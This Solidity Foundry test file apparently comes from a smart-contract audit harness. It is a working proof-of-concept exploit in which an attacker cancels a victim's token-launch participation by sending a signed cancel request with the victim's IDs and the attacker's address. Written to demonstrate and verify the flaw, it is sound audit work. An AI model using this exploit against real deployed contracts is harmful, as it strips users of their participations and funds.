// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setupLaunchGroup();

        bytes32 victimParticipationId = "victimParticipation";
        bytes32 victimUserId = "victimUser";
        _createVictimParticipation(victimParticipationId, victimUserId);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _victim(user1);

        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: victimParticipationId,
            userId: victimUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeWithSelector(Launch.cancelParticipation.selector, req, sig);
        bool ok = _bypass("attacker cancels victim participation", address(launch), data);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(victimParticipationId);
        assertEq(info.tokenAmount, 0, "victim participation not canceled");
    }

    function _createVictimParticipation(bytes32 participationId, bytes32 userId) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
